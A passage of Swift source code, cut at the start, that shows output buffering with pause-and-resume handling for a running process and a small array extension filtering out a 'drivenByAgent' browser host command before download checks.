            if !isPaused, !released, bytes.count >= 300_000 {
                isPaused = true
                await withCheckedContinuation { continuation = $0 }
            }
        case .resized: break
        case let .exited(status): exitCode = status; hasExited = true
        }
    }
    func resume() { released = true; continuation?.resume(); continuation = nil }
}

private extension Array where Element == BrowserHostCommand {
    /// The commands without the host's word of who drives the tab (`drivenByAgent`), which the checks of downloads leave
    /// aside.
    var leavingDrivers: [BrowserHostCommand] { filter { if case .drivenByAgent = $0 { false } else { true } } }
}
